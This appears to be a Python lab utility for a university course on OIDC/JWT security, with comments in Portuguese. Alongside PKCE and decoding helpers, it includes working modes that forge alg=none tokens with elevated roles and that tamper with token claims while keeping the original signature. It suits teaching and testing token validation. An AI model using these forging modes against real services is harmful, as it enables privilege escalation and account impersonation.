"""
oidc_lab.py - utilitario do laboratorio M3 (Seguranca de Sistemas Computacionais, UNIVALI 2026/2).
Sem dependencias externas (Python 3.8+). Use SOMENTE contra o ambiente local do laboratorio.

  python oidc_lab.py pkce
      gera um code_verifier e o code_challenge (S256) correspondente

  curl ... | python oidc_lab.py campo access_token
      extrai um campo da resposta JSON lida da entrada padrao

  python oidc_lab.py decodificar <token>
      mostra cabecalho e payload do JWT (NAO valida nada!)

  python oidc_lab.py forjar-none <token> '{"realm_access":{"roles":["gestor"]}}'
      troca o cabecalho para alg=none, aplica as alteracoes e remove a assinatura

  python oidc_lab.py adulterar <token> '{"matricula":"2026002"}'
      aplica as alteracoes no payload e MANTEM a assinatura original (agora invalida)
"""
import base64
import hashlib
import json
import secrets
import sys


def b64d(parte):
    return json.loads(base64.urlsafe_b64decode(parte + "=" * (-len(parte) % 4)))


def b64e(obj):
    return base64.urlsafe_b64encode(json.dumps(obj, separators=(",", ":")).encode()).rstrip(b"=").decode()


def main():
    if len(sys.argv) < 2:
        print(__doc__)
        sys.exit(1)
    acao = sys.argv[1]
    if acao == "pkce":
        ver = secrets.token_urlsafe(48)
        ch = base64.urlsafe_b64encode(hashlib.sha256(ver.encode()).digest()).rstrip(b"=").decode()
        print(f"VERIFIER={ver}")
        print(f"CHALLENGE={ch}")
        return
    if acao == "campo":
        dados = json.load(sys.stdin)
        if sys.argv[2] not in dados:
            sys.exit(f"campo ausente; resposta recebida: {json.dumps(dados, ensure_ascii=False)}")
        print(dados[sys.argv[2]])
        return
    if len(sys.argv) < 3:
        print(__doc__)
        sys.exit(1)
    cab, carga, assin = sys.argv[2].strip().split(".")
    mudancas = json.loads(sys.argv[3]) if len(sys.argv) > 3 else {}
    if acao == "decodificar":
        print("CABECALHO:", json.dumps(b64d(cab), indent=2, ensure_ascii=False))
        print("PAYLOAD:", json.dumps(b64d(carga), indent=2, ensure_ascii=False))
        print("(decodificar NAO e validar: a assinatura nao foi verificada)")
    elif acao == "forjar-none":
        print(b64e({"alg": "none", "typ": "JWT"}) + "." + b64e(b64d(carga) | mudancas) + ".")
    elif acao == "adulterar":
        print(cab + "." + b64e(b64d(carga) | mudancas) + "." + assin)
    else:
        print(__doc__)
        sys.exit(1)


if __name__ == "__main__":
    main()
